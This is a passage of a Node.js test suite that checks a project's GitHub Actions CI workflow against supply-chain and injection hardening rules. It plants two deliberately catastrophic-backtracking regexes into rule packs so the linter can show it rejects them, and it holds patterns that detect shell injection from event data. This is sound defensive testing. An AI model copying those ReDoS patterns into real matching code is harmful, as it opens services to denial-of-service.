/**
 * Structural validation of `.github/workflows/ci.yml` and the smoke scripts (Task 001-26,
 * TC-UNIT-01). Parses the workflow with `yaml` and asserts the release gates of ARCHITECTURE.md
 * section 10.2: least privilege, SHA-pinned actions, job timeouts, and every required step/flag.
 *
 * Gate commands are matched as WHOLE trimmed lines of `run:` / step `env:` scripts with comment
 * lines removed, so a command that only appears in a comment or as a substring does not count.
 * Steps may not be made non-blocking (`|| true`, `continue-on-error`, `if:`) except an explicit
 * allowlist: `if: always()` on publish/cleanup steps and the advisory base-image digest step.
 */
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import YAML from 'yaml';
import { ciSurface, firstDiff, heredocDelims, joinLogical, parseScript, quoteStackOpen, scriptLogical, stripComment } from './_ci-script.mjs';

const REPO = path.resolve(fileURLToPath(new URL('../..', import.meta.url)));
const WORKFLOW = path.join(REPO, '.github', 'workflows', 'ci.yml');
const text = fs.readFileSync(WORKFLOW, 'utf8');
const wf = YAML.parse(text);
const jobs = wf.jobs;

const SHA_RE = /^[0-9a-f]{40}$/;
const stepsOf = (job) => job.steps ?? [];
const scriptsOf = (step) => [step.run ?? '', ...Object.values(step.env ?? {}).map(String)];
/** Trimmed non-empty, non-comment lines of every run/env script of a step or a whole job. */
const linesOfScripts = (scripts) =>
  scripts
    .flatMap((s) => s.split('\n'))
    .map((l) => l.trim())
    .filter((l) => l !== '' && !l.startsWith('#'));
const linesOfStep = (step) => linesOfScripts(scriptsOf(step));
const linesOf = (job) => stepsOf(job).flatMap(linesOfStep);
const usesOf = (job) => stepsOf(job).filter((s) => s.uses).map((s) => s.uses);
const stepNamed = (job, re) => {
  const hits = stepsOf(job).filter((s) => re.test(s.name ?? ''));
  assert.equal(hits.length, 1, `expected exactly one step matching ${re}, got ${hits.length}`);
  return hits[0];
};
const indexOfStep = (job, step) => stepsOf(job).indexOf(step);
/** Whole-line assertion; `re` is anchored automatically. */
function assertLine(lines, re, what = String(re)) {
  const anchored = new RegExp(`^(?:${re.source})$`, re.flags);
  assert.ok(lines.some((l) => anchored.test(l)), `missing whole line: ${what}`);
}
const literal = (s) => new RegExp(s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'));
const lit = (job, s) => assertLine(linesOf(job), literal(s), s);

test('workflow parses and defines the gate jobs', () => {
  assert.equal(wf.name, 'ci');
  for (const j of ['schemas-assets', 'typescript', 'python', 'unicode', 'lint-rules', 'parity', 'advisories', 'offline-eval', 'container', 'container-arm64']) {
    assert.ok(jobs[j], `missing job ${j}`);
  }
});

test('least privilege, bash -eo pipefail, concurrency, no secrets / pull_request_target', () => {
  assert.deepEqual(wf.permissions, { contents: 'read' });
  for (const [name, job] of Object.entries(jobs)) {
    assert.equal(job.permissions, undefined, `job ${name} must not widen permissions`);
    assert.equal(job.if, undefined, `job ${name} must not be conditional`);
  }
  assert.equal(wf.defaults?.run?.shell, 'bash', 'defaults.run.shell must be bash (-eo pipefail)');
  assert.ok(wf.concurrency?.group, 'concurrency group required');
  // Push runs get a unique group (run id): only pull_request runs can be superseded. `cancel-in-progress` is a literal
  // boolean: an expression there makes checkov drop the whole workflow silently (schema oneOf matches twice).
  assert.equal(wf.concurrency.group, "ci-${{ github.workflow }}-${{ github.event_name == 'pull_request' && github.ref || github.run_id }}");
  assert.strictEqual(wf.concurrency['cancel-in-progress'], true);
  assert.ok(!('pull_request_target' in (wf.on ?? {})), 'pull_request_target is forbidden');
  assert.ok(!/secrets[.[]/.test(text), 'workflow must not use secrets');
  assert.equal(String(wf.env.CI), 'true');
  for (const [name, job] of Object.entries(jobs)) {
    assert.ok(!('CI' in (job.env ?? {})), `job ${name} must not override CI`);
  }
});

test('every job has a timeout and every action is pinned by full commit SHA (no floating tags)', () => {
  for (const [name, job] of Object.entries(jobs)) {
    assert.ok(Number.isInteger(job['timeout-minutes']) && job['timeout-minutes'] > 0, `job ${name}: timeout-minutes`);
    for (const u of usesOf(job)) {
      const [, ref] = u.split('@');
      assert.ok(SHA_RE.test(ref ?? ''), `job ${name}: ${u} must be pinned by a full 40-hex commit SHA`);
    }
    for (const s of stepsOf(job).filter((x) => x.uses?.startsWith('actions/checkout@'))) {
      assert.equal(s.with?.['persist-credentials'], false, `job ${name}: checkout must not persist credentials`);
    }
  }
  const all = Object.values(jobs).flatMap(usesOf);
  for (const a of ['actions/checkout', 'actions/setup-node', 'actions/setup-python', 'actions/upload-artifact']) {
    assert.ok(all.some((u) => u.startsWith(`${a}@`)), `${a} not used`);
  }
});

test('no gate step is made non-blocking; only the allowlisted always()/advisory steps are conditional', () => {
  assert.deepEqual(wf.defaults, { run: { shell: 'bash' } }, 'workflow defaults must be exactly run.shell=bash');
  for (const [jn, job] of Object.entries(jobs)) {
    assert.ok(!('continue-on-error' in job), `${jn}: job-level continue-on-error is forbidden`);
    assert.ok(!('defaults' in job), `${jn}: job-level defaults (shell override) are forbidden`);
    assert.ok(!('exclude' in (job.strategy?.matrix ?? {})), `${jn}: strategy.matrix.exclude is forbidden`);
    assert.ok(!('shell' in (job.defaults?.run ?? {})), `${jn}: shell override`);
    for (const step of stepsOf(job)) {
      assert.ok(!('shell' in step), `${jn}: step-level shell: is forbidden (bash -eo pipefail only)`);
    }
    for (const step of stepsOf(job)) {
      const label = `${jn}: ${step.name ?? step.uses ?? step.run?.split('\n')[0]}`;
      for (const line of scriptsOf(step).flatMap((s) => s.split('\n'))) {
        if (line.trim().startsWith('#')) continue;
        assert.ok(!/\|\|\s*(true|:|exit\s+0)\b/.test(line), `${label}: swallowing failures with "|| true" is forbidden`);
        assert.ok(!/\bset \+e\b/.test(line), `${label}: set +e is forbidden`);
      }
      if ('continue-on-error' in step) {
        assert.match(step.name ?? '', /^Base-image digest freshness/, `${label}: continue-on-error is not allowed`);
      }
      if ('if' in step) {
        assert.equal(String(step.if), 'always()', `${label}: only if: always() is allowed`);
        const ok = step.uses?.startsWith('actions/upload-artifact@') || /summary|^Stop |^Dump /i.test(step.name ?? '');
        assert.ok(ok, `${label}: if: always() only on publish/cleanup steps`);
      }
      // Untrusted event data must never reach a shell; only matrix values may be interpolated.
      for (const m of (step.run ?? '').matchAll(/\$\{\{\s*([^}]*?)\s*\}\}/g)) {
        assert.match(m[1], /^matrix\./, `${label}: \${{ ${m[1]} }} inside run: is forbidden`);
      }
      assert.ok(!/\$\{\{\s*github\.(event|head_ref)/.test(step.run ?? ''), `${label}: github.event/head_ref in run:`);
    }
  }
});

test('gate 1: schemas, asset pins, default-v1 without stop (the check is executed against mutants)', () => {
  const job = jobs['schemas-assets'];
  lit(job, 'npm ci --ignore-scripts --no-audit');
  lit(job, 'npm run build');
  lit(job, 'node --test ts/test/schemas.test.mjs ts/test/assets.test.mjs');
  const step = stepNamed(job, /^default-v1 policy contains no stop action/);
  const run = (policyText) => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-nostop-'));
    try {
      fs.mkdirSync(path.join(tmp, 'assets', 'policies'), { recursive: true });
      fs.writeFileSync(path.join(tmp, 'assets', 'policies', 'default-v1.yaml'), policyText);
      return spawnSync('bash', ['-eo', 'pipefail', '-c', step.run], {
        cwd: tmp,
        encoding: 'utf8',
        env: { ...process.env, NODE_PATH: path.join(REPO, 'node_modules') },
      });
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  };
  const real = fs.readFileSync(path.join(REPO, 'assets', 'policies', 'default-v1.yaml'), 'utf8');
  const ok = run(real);
  assert.equal(ok.status, 0, ok.stderr);
  assert.notEqual(run(real.replace('critical: mark', 'critical: stop')).status, 0, 'a stop action must fail the step');
  assert.notEqual(run(`${real}\nextra:\n  stop: true\n`).status, 0, 'a stop key must fail the step');
  const pins = stepNamed(job, /^verifyAssetPins/);
  assert.match(pins.run, /verifyAssetPins\(\)/);
});

test('gate 2: Node 22 + 24, ignore-scripts install + single build, npm test with CI + INGUARD_PYTHON, TS smoke', () => {
  const job = jobs.typescript;
  assert.deepEqual(job.strategy.matrix.node.map(String), ['22', '24']);
  for (const l of ['npm ci --ignore-scripts --no-audit', 'npm run build', 'npm test', 'npm ci --prefix eval --ignore-scripts --no-audit', 'npm --prefix eval run patch', 'bash scripts/smoke-install-ts.sh', ".venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .", 'echo "INGUARD_PYTHON=$GITHUB_WORKSPACE/.venv/bin/python" >> "$GITHUB_ENV"']) {
    lit(job, l);
  }
  const l = linesOf(job);
  assert.ok(l.indexOf('npm ci --prefix eval --ignore-scripts --no-audit') < l.indexOf('npm test'), 'eval/node_modules must exist before npm test');
  const co = stepsOf(job).find((s) => s.uses?.startsWith('actions/checkout@'));
  assert.equal(co.with['fetch-depth'], 0, 'git+file:// smoke needs the full history');
  assert.ok(!linesOf(job).some((x) => /INGUARD_SMOKE_SKIP_GIT/.test(x)), 'CI must not skip the git+file path');
});

/** Gate 3 keeps the CI-only Python smoke wired: a step that runs the script with the venv interpreter. */
function assertSmokeWired(job) {
  assertLine(linesOf(job), literal('bash scripts/smoke-install-py.sh'), 'bash scripts/smoke-install-py.sh');
  const smoke = stepsOf(job).find((s) => s.run?.trim() === 'bash scripts/smoke-install-py.sh');
  assert.ok(smoke, 'gate 3 must run scripts/smoke-install-py.sh in its own step');
  assert.equal(smoke.env?.PYTHON, '${{ github.workspace }}/.venv/bin/python');
}

test('gate 3: Python 3.12 + 3.14, pytest, smoke builds sdist+wheel, unicode divergence (dump even on failure)', () => {
  const job = jobs.python;
  const versions = job.strategy.matrix.python.map(String);
  assert.ok(versions.includes('3.12') && versions.includes('3.14'));
  lit(job, ".venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .");
  lit(job, '.venv/bin/python -m pytest -q');
  assertSmokeWired(job);
  assert.ok(!linesOf(job).some((x) => /--outdir\s+"?\.?\/?dist\b/.test(x)), 'never build into ./dist');

  const u = jobs.unicode;
  assertLine(linesOf(u), /PYTHON="\$\(command -v python\)" node ts\/scripts\/unicode-divergence\.mjs --check/);
  checkUnicode(jobs);
  const dump = stepNamed(u, /^Dump the Python table/);
  assertLine(linesOfStep(dump), /PROG="\$\(node ts\/scripts\/unicode-divergence\.mjs --dump-python\)"/);
  assertLine(linesOfStep(dump), /python -I -c "\$PROG" > "\$RUNNER_TEMP\/py-\$\{\{ matrix\.python \}\}-unicode\.txt"/);
  assert.ok(!dump.run.includes('-c "$(node'), 'the dump program must be captured first so a node failure fails the step');
  assert.equal(dump.if, 'always()', 'dump must run when --check fails');
  const checkIdx = indexOfStep(u, stepNamed(u, /^Fail on any Node\/Python divergence/));
  const dumpIdx = indexOfStep(u, dump);
  const upIdx = stepsOf(u).findIndex((s) => s.uses?.startsWith('actions/upload-artifact@'));
  assert.ok(checkIdx < dumpIdx && dumpIdx < upIdx);
  assert.equal(stepsOf(u)[upIdx].if, 'always()', 'dump upload must run when --check fails');
  assert.ok(u.strategy.matrix.include.some((m) => String(m.python) === '3.12' && String(m.node) === '22'));
  assert.ok(u.strategy.matrix.include.some((m) => String(m.python) === '3.12' && String(m.node) === '24'));
});

const GATE4_DIST = path.join(REPO, 'dist', 'esm', 'rules', 'index.js');
const gate4Python = (env) => env.INGUARD_PYTHON ?? path.join(REPO, '.venv', 'bin', 'python');
/** AC-11.3: run when dist/ and a Python exist; otherwise skip with a stated reason, but FAIL when CI is set. */
function gate4Decision(env, exists) {
  const missing = [];
  if (!exists(GATE4_DIST)) missing.push('dist/esm/rules/index.js (run `npm run build`)');
  const py = gate4Python(env);
  if (!exists(py)) missing.push(`a Python interpreter (${py}; create .venv or set INGUARD_PYTHON)`);
  if (missing.length === 0) return { action: 'run' };
  if (env.CI) return { action: 'fail', message: `gate 4 execution test needs ${missing.join(' and ')}` };
  return { action: 'skip', reason: `gate 4 execution test needs ${missing.join(' and ')}; with CI set it fails instead of skipping` };
}
/** Runs one lint step of ci.yml in a temp tree whose assets/rules is a copy of `rulesDir` (or empty when null). */
function runLintStep(step, rulesDir, py) {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-lint-'));
  try {
    if (rulesDir === null) fs.mkdirSync(path.join(tmp, 'assets', 'rules'), { recursive: true });
    else fs.cpSync(rulesDir, path.join(tmp, 'assets', 'rules'), { recursive: true });
    fs.symlinkSync(path.join(REPO, 'dist'), path.join(tmp, 'dist'));
    return spawnSync('bash', ['-eo', 'pipefail', '-c', step.run.replaceAll('.venv/bin/python', py)], {
      cwd: tmp,
      encoding: 'utf8',
      env: { ...process.env, NODE_PATH: path.join(REPO, 'node_modules'), PYTHONPATH: path.join(REPO, 'python') },
    });
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
}
const lintSteps = (jobsObj) => {
  const job = jobsObj['lint-rules'];
  return [['ts', stepNamed(job, /^lintRulePack over assets\/rules \(TypeScript\)/)], ['py', stepNamed(job, /^lint_rule_pack over assets\/rules \(Python\)/)]];
};
/** AC-11.2: both lint steps must exit non-zero when assets/rules holds no `*.yaml` pack (empty dir, or only other files). */
function gate4EmptyProblems(yamlText, py) {
  const out = [];
  const other = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-notyaml-'));
  try {
    fs.writeFileSync(path.join(other, 'README.md'), 'not a pack\n');
    for (const [label, step] of lintSteps(YAML.parse(yamlText).jobs)) {
      for (const [what, dir] of [['empty', null], ['no *.yaml', other]]) {
        const r = runLintStep(step, dir, py);
        if (r.status === 0) out.push(`${label} lint step exits 0 on an ${what} assets/rules`);
      }
    }
  } finally {
    fs.rmSync(other, { recursive: true, force: true });
  }
  return out;
}

test('gate 4 execution test: skips with a reason without CI, fails with CI, when dist/ or the venv is missing (AC-11.3)', () => {
  const none = () => false;
  const only = (...have) => (f) => have.includes(f);
  const real = (env) => gate4Decision(env, only(GATE4_DIST, gate4Python(env)));
  assert.deepEqual(real({}), { action: 'run' });
  const noDist = gate4Decision({}, only(gate4Python({})));
  assert.equal(noDist.action, 'skip');
  assert.match(noDist.reason, /dist\/esm\/rules\/index\.js.*npm run build/);
  assert.equal(gate4Decision({}, only(GATE4_DIST)).action, 'skip', 'no Python and no CI: skip');
  assert.match(gate4Decision({}, only(GATE4_DIST)).reason, /Python interpreter/);
  assert.equal(gate4Decision({}, none).action, 'skip');
  for (const have of [none, only(GATE4_DIST), only(gate4Python({}))]) {
    const d = gate4Decision({ CI: 'true' }, have);
    assert.equal(d.action, 'fail', 'with CI set a missing prerequisite fails');
    assert.match(d.message, /gate 4 execution test needs/);
  }
  assert.equal(gate4Decision({ CI: 'true', INGUARD_PYTHON: '/x/py' }, only(GATE4_DIST, '/x/py')).action, 'run');
  assert.equal(gate4Decision({ CI: 'true', INGUARD_PYTHON: '/x/py' }, only(GATE4_DIST)).action, 'fail', 'INGUARD_PYTHON is honoured and checked');
});

test('gate 4: dual-runtime lintRulePack steps pass on the real rules and fail on a planted bad rule', (t) => {
  const job = jobs['lint-rules'];
  const tsStep = stepNamed(job, /^lintRulePack over assets\/rules \(TypeScript\)/);
  const pyStep = stepNamed(job, /^lint_rule_pack over assets\/rules \(Python\)/);
  assert.match(tsStep.run, /import \{ loadRulePack, lintRulePack \} from '\.\/dist\/esm\/rules\/index\.js'/);
  assert.match(pyStep.run, /from inguard\.rules import load_rule_pack, lint_rule_pack/);
  const decision = gate4Decision(process.env, fs.existsSync);
  if (decision.action === 'skip') { t.skip(decision.reason); return; }
  assert.notEqual(decision.action, 'fail', decision.message);
  const PY = gate4Python(process.env);

  const realRules = path.join(REPO, 'assets', 'rules');
  const runStep = (step, rulesDir) => runLintStep(step, rulesDir, PY);
  // Two planted rules: (1) one the loader rejects (nested quantifier in the RU pack); (2) one that
  // loads but fails only lintRulePack's ReDoS probe (corpus/rules.json `probe-only-chains-5`, EN
  // pack) - this kills a step that drops the `!ok` check or loads without linting.
  const PLANTS = [
    ['loader-rejected', 'ru-core.yaml', "(?:x+x+)+y"],
    ['lint-only', 'en-core.yaml', 'a{0,32}a{0,32}bca{0,32}a{0,32}bca{0,32}a{0,32}bca{0,32}a{0,32}bca{0,32}a{0,32}bcz'],
  ];
  for (const [label, step] of [['ts', tsStep], ['py', pyStep]]) {
    const ok = runStep(step, realRules);
    assert.equal(ok.status, 0, `${label} lint step must pass on the real rules: ${ok.stdout}${ok.stderr}`);
  }
  for (const [plant, file, pattern] of PLANTS) {
    const bad = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-badrules-'));
    try {
      fs.cpSync(realRules, bad, { recursive: true });
      fs.appendFileSync(
        path.join(bad, file),
        `\n  - id: "planted-bad"\n    family: "override"\n    description: "planted"\n    pattern: '${pattern}'\n`,
      );
      for (const [label, step] of [['ts', tsStep], ['py', pyStep]]) {
        const ko = runStep(step, bad);
        assert.notEqual(ko.status, 0, `${label} lint step must FAIL on a planted ${plant} rule: ${ko.stdout}${ko.stderr}`);
      }
    } finally {
      fs.rmSync(bad, { recursive: true, force: true });
    }
  }
});

test('gate 4: both lint steps fail on an assets/rules without a *.yaml pack, and the check is executed against a mutant (AC-11.2)', (t) => {
  const decision = gate4Decision(process.env, fs.existsSync);
  if (decision.action === 'skip') { t.skip(decision.reason); return; }
  assert.notEqual(decision.action, 'fail', decision.message);
  const PY = gate4Python(process.env);
  assert.deepEqual(gate4EmptyProblems(text, PY), []);
  // mutants: the count guard removed from either step makes that step exit 0 on an empty directory
  const noTs = mutate(text, "          if (packs.length === 0) { console.error('no *.yaml rule packs in assets/rules'); process.exit(1); }\n", '');
  assert.match(gate4EmptyProblems(noTs, PY).join('\n'), /^ts lint step exits 0 on an empty assets\/rules/m);
  const noPy = mutate(text, "          if not packs:\n              print('no *.yaml rule packs in assets/rules', file=sys.stderr)\n              sys.exit(1)\n", '');
  assert.match(gate4EmptyProblems(noPy, PY).join('\n'), /^py lint step exits 0 on an empty assets\/rules/m);
});

const PROJECT_FORM = '--no-deps --no-index --no-build-isolation';

test('C-1: every venv gets the hash-pinned pip first; python -m build is --no-isolation', () => {
  const lock = fs.readFileSync(path.join(REPO, 'scripts', 'requirements-pip.lock'), 'utf8');
  assert.match(lock, /^pip==\d+\.\d+(\.\d+)? --hash=sha256:[0-9a-f]{64}$/m);
  const LOCK_ARGS = '--require-hashes --only-binary=:all: -r scripts/requirements-pip.lock';
  for (const [jn, job] of Object.entries(jobs)) {
    const lines = linesOf(job);
    const created = new Map(); // venv dir -> index of its lock line
    lines.forEach((line, i) => {
      const v = /^python -m venv (\S+)$/.exec(line);
      if (v) {
        const dir = v[1].replace(/^"|"$/g, '');
        const bin = v[1].endsWith('"') ? `${v[1].slice(0, -1)}/bin/python"` : `${v[1]}/bin/python`;
        assert.equal(lines[i + 1], `${bin} -m pip install ${LOCK_ARGS}`, `${jn}: venv ${dir} must install requirements-pip.lock before any other pip use`);
        created.set(v[1], i + 1);
      }
      assert.ok(!/(^|\s)python3? -m pip\b|^pip3? /.test(line), `${jn}: pip must run from a venv interpreter, got: ${line}`);
      const use = /^("?[^\s"]+"?)\/bin\/python"? -m pip install (?!--require-hashes)/.exec(line) ?? /^("?[^\s]+?)\/bin\/python"? -m pip install (?!--require-hashes)/.exec(line);
      if (use) {
        const key = [...created.keys()].find((k) => line.startsWith(`${k.replace(/"$/, '')}/bin/python`));
        assert.ok(key !== undefined && created.get(key) < i, `${jn}: pip install before the pip lock in its venv: ${line}`);
      }
      if (/-m build\b/.test(line)) assert.match(line, /--no-isolation/, `${jn}: python -m build must be --no-isolation`);
      assert.ok(!/\bpipx?\s+install\b/.test(line) || /-m pip install/.test(line), `${jn}: bare pip install`);
    });
    assert.ok(created.size > 0 || !lines.some((l) => /-m pip /.test(l)), `${jn}: pip used without a created venv`);
  }

  assert.deepEqual(c1SmokeProblems(fs.readFileSync(path.join(REPO, 'scripts', 'smoke-install-py.sh'), 'utf8')), []);
});

/** The build block of scripts/smoke-install-py.sh, contiguous and verbatim; no other command may name the build venv. */
const SMOKE_BUILD_BLOCK = [
  'BUILD_VENV="$WORK/venv-build"',
  '[ ! -e "$BUILD_VENV" ] || fail "build venv path already exists"',
  'log "creating the build venv (hash-pinned pip, hash-locked build toolchain)"',
  '"$PY" -m venv "$BUILD_VENV"',
  '"$BUILD_VENV/bin/python" -m pip install --quiet --require-hashes --only-binary=:all: -r "$PIP_LOCK"',
  '"$BUILD_VENV/bin/python" -m pip install --quiet --require-hashes --only-binary=:all: -r "$BUILD_LOCK"',
  'DIST="$WORK/dist"',
  'mkdir -p "$DIST"',
  'log "python -m build --no-isolation --wheel --sdist --outdir $DIST"',
  '(cd "$REPO_ROOT" && "$BUILD_VENV/bin/python" -m build --no-isolation --wheel --sdist --outdir "$DIST" "$REPO_ROOT")',
];
function smokeBuildBlockProblems(sh) {
  const out = [];
  const code = scriptLogical(sh);
  const at = code.indexOf(SMOKE_BUILD_BLOCK[0]);
  if (at === -1 || code.slice(at, at + SMOKE_BUILD_BLOCK.length).join('\n') !== SMOKE_BUILD_BLOCK.join('\n')) out.push('the build block (BUILD_VENV= ... -m build) must be present, contiguous and verbatim');
  code.forEach((l, i) => {
    const inBlock = at !== -1 && i >= at && i < at + SMOKE_BUILD_BLOCK.length;
    if (!inBlock && /BUILD_VENV|venv-build/.test(l)) out.push(`a command outside the build block names the build venv: ${l}`);
  });
  return out;
}

/** C-1 on the smoke script: every venv pip-locked first; the build runs --no-isolation in the build venv that holds the build lock. */
function c1SmokeProblems(sh) {
  const out = [...smokeBuildBlockProblems(sh)];
  const code = sh.split('\n').map((l) => l.trim()).filter((l) => l !== '' && !l.startsWith('#'));
  if (!code.includes('PIP_LOCK="$REPO_ROOT/scripts/requirements-pip.lock"')) out.push('PIP_LOCK line missing');
  if (!code.includes('BUILD_LOCK="$REPO_ROOT/docker/requirements-build.lock"')) out.push('BUILD_LOCK line missing');
  let venvs = 0;
  code.forEach((line, i) => {
    const v = /^"\$PY" -m venv ("\$[A-Za-z_]+")$/.exec(line);
    if (!v) return;
    venvs += 1;
    const next = code[i + 1];
    const bin = `${v[1].slice(0, -1)}/bin/python"`;
    if (!(next.startsWith(`${bin} -m pip install `) && next.includes('--require-hashes --only-binary=:all: -r "$PIP_LOCK"'))) out.push(`venv ${v[1]} must be followed by the pip-lock install, got: ${next}`);
  });
  if (venvs < 2) out.push('build venv and install venv(s) expected');
  const builds = code.map((l, i) => [l, i]).filter(([l]) => /-m build\b/.test(l) && !/^(?:log|echo|printf)\s/.test(l));
  if (builds.length !== 1) out.push(`exactly one \`-m build\` line expected, got ${builds.length}`);
  else {
    const [line, idx] = builds[0];
    if (!line.includes('--no-isolation')) out.push('smoke build must be --no-isolation');
    // the interpreter of the build is the one that installed the hash-locked build toolchain
    const lockLine = code.slice(0, idx).find((l) => /-m pip install .*--require-hashes --only-binary=:all: -r "\$BUILD_LOCK"$/.test(l));
    const interp = lockLine === undefined ? null : /^("[^"]+") -m pip install /.exec(lockLine)?.[1] ?? null;
    if (interp === null) out.push('hash-locked build toolchain must precede the build');
    else if (!/^"\$[A-Za-z_]+\/bin\/python"$/.test(interp) || !line.includes(`${interp} -m build `)) out.push(`the build must run with the venv interpreter that holds the build lock (${interp}), not "$PY": ${line}`);
  }
  const bv = code.filter((l) => /^(?:export\s+|local\s+|readonly\s+)?BUILD_VENV=/.test(l));
  if (bv.length !== 1 || bv[0] !== 'BUILD_VENV="$WORK/venv-build"') out.push(`BUILD_VENV must be assigned exactly once, as BUILD_VENV="$WORK/venv-build" (got ${JSON.stringify(bv)})`);
  if (code.some((l) => /(?:^|[\s;&|(])ln\s/.test(l))) out.push('ln in the smoke script (a pre-created build venv symlink)');
  if (code.some((l) => /^(?:ln|cp|mv|install)\s/.test(l) && /(?:^|[\s/])bin\/python/.test(l))) out.push('ln / cp / mv / install onto a venv bin/python would fake the build interpreter');
  if (code.some((l) => /-m pip install/.test(l) && !l.includes('--require-hashes') && !l.includes(PROJECT_FORM))) out.push('only the project install may skip --require-hashes (and then it is the project form)');
  return out;
}

const LATENCY_STEP_PINNED = [
  'node -e "',
  "const t = JSON.parse(require('node:fs').readFileSync(process.argv[1], 'utf8'));",
  'const l = t.sidecar && t.sidecar.latencies_ms;',
  'if (!Array.isArray(l) || l.length < 1 || !l.every((x) => Number.isFinite(x) && x >= 0)) {',
  "console.error('telemetry.sidecar.latencies_ms missing or invalid', JSON.stringify(t.sidecar));",
  'process.exit(1);',
  '}',
  "console.log('sidecar latencies_ms (' + l.length + ' windows) published');",
  '" "$RUNNER_TEMP/parity/parity-output.txt"',
].join('\n');
const DOCKER_PINNED = [
  'docker run --rm --network=none --read-only --tmpfs /tmp',
  '--cap-drop=ALL --security-opt=no-new-privileges',
  '--user "$(id -u):$(id -g)"',
  '-v "$GITHUB_WORKSPACE:/work:ro"',
  '-v "$GITHUB_WORKSPACE/eval/node_modules:/work/eval/node_modules:ro"',
  '-v "$OUT:/out"',
  '-w /work',
  '-e INGUARD_OUT=/out',
  '-e NODE_USE_ENV_PROXY=1',
  '-e PROMPTFOO_DISABLE_TELEMETRY=1',
  '-e PROMPTFOO_DISABLE_REMOTE_GENERATION=true',
  '-e PROMPTFOO_DISABLE_UPDATE=1',
  '-e PROMPTFOO_DISABLE_SHARING=1',
  '"$NODE_IMAGE" bash /work/eval/pf-sandbox.sh',
].join(' ');

function checkGate5(jobsObj) {
  const job = jobsObj.parity;
  const versions = job.strategy.matrix.python.map(String);
  assert.ok(versions.includes('3.12') && versions.includes('3.14'));
  const setupPy = stepsOf(job).find((s) => s.uses?.startsWith('actions/setup-python@'));
  assert.equal(setupPy.with['python-version'], '${{ matrix.python }}');
  const l = linesOf(job);
  assertLine(l, /echo "INGUARD_PYTHON=\$GITHUB_WORKSPACE\/\.venv\/bin\/python" >> "\$GITHUB_ENV"/);
  assertLine(l, /node scripts\/run-parity\.mjs \| tee "\$RUNNER_TEMP\/parity\/parity-output\.txt"/);
  const fixture = stepNamed(job, /^Build the synthetic ONNX fixture/);
  assert.match(fixture.run, /make_synthetic_onnx import build_synthetic_model_dir/);
  assertLine(linesOfStep(fixture), /PYTHONPATH=python\/tests\/synthetic \.venv\/bin\/python - "\$RUNNER_TEMP\/sidecar-model" "\$GITHUB_ENV" <<'PYEOF'/);
  for (const v of ['INGUARD_MODEL_DIR', 'INGUARD_MODEL_SHA256', 'INGUARD_TOKENIZER_SHA256', 'INGUARD_SIDECAR_URL']) {
    assert.ok(fixture.run.includes(`${v}=`), `fixture step must export ${v}`);
  }
  // Task 002-22: the same step also builds the byte-level BPE fixture and exports its three variables.
  assert.match(fixture.run, /bpe = build_synthetic_model_dir\(bpe_root, "bpe"\)/, 'fixture step must build the BPE fixture with build_synthetic_model_dir(<dir>, "bpe")');
  for (const v of ['INGUARD_BPE_MODEL_DIR={bpe.model_dir}', 'INGUARD_BPE_MODEL_SHA256={bpe.model_sha256}', 'INGUARD_BPE_TOKENIZER_SHA256={bpe.tokenizer_sha256}']) {
    assert.ok(fixture.run.includes(`f.write(f"${v}\\n")`), `fixture step must write ${v} to $GITHUB_ENV`);
  }
  const start = stepNamed(job, /^Start the sidecar/);
  assert.match(start.run, /\.venv\/bin\/python -m inguard\.sidecar --host 127\.0\.0\.1 --port "\$INGUARD_SIDECAR_PORT"/);
  assert.match(start.run, /curl -fsS .*\/healthz/);
  assert.ok(
    start.run.includes('grep "\\"model_sha256\\":\\"$INGUARD_MODEL_SHA256\\"" >/dev/null'),
    'healthz wait must require the fixture model_sha256 in the body (a foreign 200 is not ready)',
  );
  assert.match(start.run, /seq 1 60\)/, 'healthz wait must be bounded');
  const gate = stepNamed(job, /^Parity gate/);
  const assertStep = stepNamed(job, /^Assert per-window sidecar latency/);
  const stop = stepNamed(job, /^Stop the sidecar/);
  assert.match(assertStep.run, /t\.sidecar && t\.sidecar\.latencies_ms/);
  assert.match(assertStep.run, /process\.exit\(1\)/);
  assert.equal(stop.if, 'always()');
  assert.match(stop.run, /kill -INT/);
  const idx = (s) => indexOfStep(job, s);
  assert.ok(idx(fixture) < idx(start) && idx(start) < idx(gate) && idx(gate) < idx(assertStep) && idx(assertStep) < idx(stop));
  // Task 002-22 (AC-10.12): the BPE live tests run after the parity gate, against the fixture built above. Each test starts its own sidecar
  // on port 0 from the test harness, so the step is exactly these two foreground commands (no background job, no condition).
  const bpe = stepNamed(job, /^Live byte-level BPE tests/);
  assert.deepEqual(scriptLogical(bpe.run), ['node --test ts/test/sidecar-bpe.test.mjs', '.venv/bin/python -m pytest python/tests/test_sidecar_bpe.py'], 'gate 5 BPE step must be exactly the two pinned test commands');
  for (const k of ['if', 'continue-on-error', 'env', 'shell']) assert.ok(!(k in bpe), `gate 5 BPE step must not have ${k}`);
  assert.ok(Number.isFinite(bpe['timeout-minutes']) && bpe['timeout-minutes'] > 0, 'gate 5 BPE step needs a positive timeout');
  assert.ok(idx(gate) < idx(bpe) && idx(bpe) < idx(stop), 'the BPE step runs after the parity gate and before the sidecar is stopped');
  const summary = stepNamed(job, /^Publish telemetry as job summary/);
  assert.equal(summary.if, 'always()');
  assert.match(summary.run, /GITHUB_STEP_SUMMARY/);
  const up = stepsOf(job).find((s) => s.uses?.startsWith('actions/upload-artifact@'));
  assert.equal(up.if, 'always()');
  assert.match(up.with.name, /\$\{\{ matrix\.python \}\}/, 'artifact names must be unique per matrix leg');
  // Pinned: the step is exactly this one command (no condition, early exit, wrapper or key that differs between CI and a temp dir) ...
  assert.deepEqual(scriptLogical(assertStep.run), [LATENCY_STEP_PINNED], 'gate 5 latency assertion step must be exactly the one pinned node -e command');
  for (const k of ['if', 'continue-on-error', 'env', 'shell']) assert.ok(!(k in assertStep), `gate 5 latency assertion step must not have ${k}`);
